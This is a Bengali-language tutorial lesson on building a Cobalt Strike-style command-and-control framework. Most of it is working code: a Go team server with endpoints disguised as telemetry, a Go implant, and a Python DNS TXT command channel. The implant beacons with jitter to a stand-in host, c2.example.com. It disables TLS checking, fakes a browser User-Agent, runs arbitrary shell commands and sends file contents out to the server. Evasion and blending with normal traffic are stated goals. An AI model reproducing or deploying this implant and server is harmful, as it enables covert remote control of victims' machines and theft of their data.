# ক্লাস ১০: Custom C2 Framework — Cobalt Strike Clone in Go 🕹️

> **লেভেল:** God-Mode | **পূর্বশর্ত:** Go programming, HTTP/TLS, Windows API basics

---

## 🎯 এই ক্লাসে যা শিখব

- C2 (Command and Control) architecture design
- HTTP/HTTPS beacon protocol implementation
- Go তে implant development
- DNS over HTTPS C2 channel
- Team Server ও Operator interface
- Detection evasion (malleable C2 profile)

---

## 🏗️ C2 Architecture

```
Operator (Attacker)
    ↓ HTTPS
Team Server (VPS/Cloud)
    ↓ Beacon callback (long-polling/sleep)
Implant (Compromised Machine)
    ↓ executes tasks
Target System Resources
```

```
C2 Components:
1. Team Server  - Central management server
2. Implant      - Runs on victim machine
3. Listener     - Receives beacon check-ins
4. Operator CLI - Send commands to implants
5. Stager       - Initial delivery mechanism
```

---

## 🖥️ Team Server (Go)

```go
// c2server/main.go
package main

import (
    "crypto/tls"
    "encoding/json"
    "fmt"
    "net/http"
    "sync"
    "time"
    "crypto/rand"
    "encoding/hex"
)

// Implant registration
type Agent struct {
    ID        string    `json:"id"`
    Hostname  string    `json:"hostname"`
    Username  string    `json:"username"`
    OS        string    `json:"os"`
    IP        string    `json:"ip"`
    LastSeen  time.Time `json:"last_seen"`
    PendingTasks []Task `json:"pending_tasks"`
    TaskResults  []Result `json:"task_results"`
}

type Task struct {
    ID      string `json:"id"`
    Command string `json:"command"`
    Args    string `json:"args"`
}

type Result struct {
    TaskID string `json:"task_id"`
    Output string `json:"output"`
    Error  string `json:"error"`
}

var (
    agents = make(map[string]*Agent)
    mu     sync.RWMutex
)

func generateID() string {
    b := make([]byte, 8)
    rand.Read(b)
    return hex.EncodeToString(b)
}

// Implant check-in handler
func handleCheckin(w http.ResponseWriter, r *http.Request) {
    var agent Agent
    json.NewDecoder(r.Body).Decode(&agent)

    mu.Lock()
    defer mu.Unlock()

    if agent.ID == "" {
        agent.ID = generateID()
    }
    agent.LastSeen = time.Now()
    agents[agent.ID] = &agent

    // Pending tasks পাঠান
    existingAgent := agents[agent.ID]
    tasks := existingAgent.PendingTasks
    existingAgent.PendingTasks = []Task{}  // Clear

    w.Header().Set("Content-Type", "application/json")
    json.NewEncoder(w).Encode(map[string]interface{}{
        "agent_id": agent.ID,
        "tasks":    tasks,
    })

    fmt.Printf("[+] Agent checked in: %s@%s (%s)\n",
        agent.Username, agent.Hostname, agent.ID)
}

// Task result handler
func handleResult(w http.ResponseWriter, r *http.Request) {
    var result Result
    json.NewDecoder(r.Body).Decode(&result)

    agentID := r.Header.Get("X-Agent-ID")

    mu.Lock()
    defer mu.Unlock()

    if agent, ok := agents[agentID]; ok {
        agent.TaskResults = append(agent.TaskResults, result)
        fmt.Printf("[+] Result from %s:\n%s\n", agentID, result.Output)
    }

    w.WriteHeader(http.StatusOK)
}

// Operator API: list agents
func handleListAgents(w http.ResponseWriter, r *http.Request) {
    mu.RLock()
    defer mu.RUnlock()

    w.Header().Set("Content-Type", "application/json")
    json.NewEncoder(w).Encode(agents)
}

// Operator API: send task
func handleSendTask(w http.ResponseWriter, r *http.Request) {
    agentID := r.URL.Query().Get("agent")
    command := r.URL.Query().Get("cmd")
    args := r.URL.Query().Get("args")

    task := Task{
        ID:      generateID(),
        Command: command,
        Args:    args,
    }

    mu.Lock()
    defer mu.Unlock()

    if agent, ok := agents[agentID]; ok {
        agent.PendingTasks = append(agent.PendingTasks, task)
        fmt.Printf("[*] Task queued for %s: %s %s\n", agentID, command, args)
        w.WriteHeader(http.StatusOK)
    } else {
        http.Error(w, "Agent not found", http.StatusNotFound)
    }
}

func main() {
    mux := http.NewServeMux()

    // Legitimate-looking endpoints (blend with normal traffic)
    mux.HandleFunc("/api/v1/telemetry", handleCheckin)
    mux.HandleFunc("/api/v1/metrics", handleResult)

    // Operator endpoints (different port / auth)
    mux.HandleFunc("/operator/agents", handleListAgents)
    mux.HandleFunc("/operator/task", handleSendTask)

    // TLS с Let's Encrypt certificate
    cfg := &tls.Config{MinVersion: tls.VersionTLS12}
    srv := &http.Server{
        Addr:      ":443",
        Handler:   mux,
        TLSConfig: cfg,
    }

    fmt.Println("[*] C2 Team Server listening on :443")
    srv.ListenAndServeTLS("cert.pem", "key.pem")
}
```

---

## 🕵️ Implant (Agent) in Go

```go
// implant/main.go
package main

import (
    "bytes"
    "crypto/tls"
    "encoding/json"
    "fmt"
    "net/http"
    "os"
    "os/exec"
    "runtime"
    "time"
    "math/rand"
)

const (
    C2_URL    = "https://c2.example.com"
    SLEEP_MIN = 30  // seconds
    SLEEP_MAX = 60  // seconds (jitter)
    USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
)

type AgentInfo struct {
    ID       string `json:"id"`
    Hostname string `json:"hostname"`
    Username string `json:"username"`
    OS       string `json:"os"`
    IP       string `json:"ip"`
}

type CheckinResponse struct {
    AgentID string `json:"agent_id"`
    Tasks   []Task `json:"tasks"`
}

type Task struct {
    ID      string `json:"id"`
    Command string `json:"command"`
    Args    string `json:"args"`
}

type Result struct {
    TaskID string `json:"task_id"`
    Output string `json:"output"`
    Error  string `json:"error"`
}

var agentID string

// TLS verification skip করুন (self-signed cert support)
var httpClient = &http.Client{
    Transport: &http.Transport{
        TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
    },
    Timeout: 30 * time.Second,
}

func getAgentInfo() AgentInfo {
    hostname, _ := os.Hostname()
    username := os.Getenv("USERNAME")
    if username == "" {
        username = os.Getenv("USER")
    }

    return AgentInfo{
        ID:       agentID,
        Hostname: hostname,
        Username: username,
        OS:       runtime.GOOS + "/" + runtime.GOARCH,
        IP:       "127.0.0.1",  // Primary IP detect করুন
    }
}

func checkin() ([]Task, error) {
    info := getAgentInfo()
    data, _ := json.Marshal(info)

    req, _ := http.NewRequest("POST", C2_URL+"/api/v1/telemetry",
                               bytes.NewBuffer(data))
    req.Header.Set("Content-Type", "application/json")
    req.Header.Set("User-Agent", USER_AGENT)

    resp, err := httpClient.Do(req)
    if err != nil {
        return nil, err
    }
    defer resp.Body.Close()

    var checkinResp CheckinResponse
    json.NewDecoder(resp.Body).Decode(&checkinResp)

    agentID = checkinResp.AgentID
    return checkinResp.Tasks, nil
}

func executeTask(task Task) Result {
    result := Result{TaskID: task.ID}

    switch task.Command {
    case "shell":
        // Shell command execute করুন
        var cmd *exec.Cmd
        if runtime.GOOS == "windows" {
            cmd = exec.Command("cmd", "/c", task.Args)
        } else {
            cmd = exec.Command("sh", "-c", task.Args)
        }

        output, err := cmd.CombinedOutput()
        result.Output = string(output)
        if err != nil {
            result.Error = err.Error()
        }

    case "upload":
        // File download করুন
        result.Output = "Upload: " + task.Args

    case "download":
        // File read করুন
        data, err := os.ReadFile(task.Args)
        if err != nil {
            result.Error = err.Error()
        } else {
            result.Output = string(data)
        }

    case "sleep":
        // Sleep duration পরিবর্তন করুন
        result.Output = "Sleep updated"

    default:
        result.Error = "Unknown command: " + task.Command
    }

    return result
}

func sendResult(result Result) {
    data, _ := json.Marshal(result)
    req, _ := http.NewRequest("POST", C2_URL+"/api/v1/metrics",
                               bytes.NewBuffer(data))
    req.Header.Set("Content-Type", "application/json")
    req.Header.Set("User-Agent", USER_AGENT)
    req.Header.Set("X-Agent-ID", agentID)

    httpClient.Do(req)
}

func main() {
    // Anti-analysis: কিছুক্ষণ ঘুমান
    time.Sleep(3 * time.Second)

    fmt.Println("[*] Agent starting...")

    for {
        tasks, err := checkin()
        if err != nil {
            time.Sleep(60 * time.Second)
            continue
        }

        // Tasks execute করুন
        for _, task := range tasks {
            result := executeTask(task)
            sendResult(result)
        }

        // Jitter sleep (না-predictable)
        sleepTime := SLEEP_MIN + rand.Intn(SLEEP_MAX-SLEEP_MIN)
        time.Sleep(time.Duration(sleepTime) * time.Second)
    }
}
```

---

## 📡 DNS-based C2

```python
#!/usr/bin/env python3
# DNS over HTTPS C2 - অত্যন্ত stealthy

# Server (DNS TXT records ব্যবহার করে commands পাঠায়)
from dnslib.server import DNSServer, DNSLogger, BaseResolver
from dnslib import RR, QTYPE, TXT

class C2Resolver(BaseResolver):
    def __init__(self):
        self.commands = {}  # agent_id → command

    def resolve(self, request, handler):
        qname = str(request.q.qname)
        # Format: <agent_id>.c2.example.com

        agent_id = qname.split('.')[0]
        command = self.commands.get(agent_id, "sleep")

        # Base64 encode করে TXT record-এ রাখুন
        import base64
        encoded = base64.b64encode(command.encode()).decode()

        reply = request.reply()
        reply.add_answer(RR(qname, QTYPE.TXT, rdata=TXT(encoded)))
        return reply

resolver = C2Resolver()
server = DNSServer(resolver, port=53, address="0.0.0.0")
server.start_thread()

# Agent: DNS query করে command নিন
# dig TXT <agent_id>.c2.example.com | base64 -d
```

---

## ✅ চেকলিস্ট

- [ ] C2 architecture বুঝেছি
- [ ] Go তে basic team server তৈরি করেছি
- [ ] Implant agent লিখেছি
- [ ] Shell command execution test করেছি
- [ ] DNS-based C2 concept বুঝেছি
- [ ] HTTP traffic legitimate মনে হচ্ছে কিনা check করেছি
- [ ] TLS certificate configure করেছি
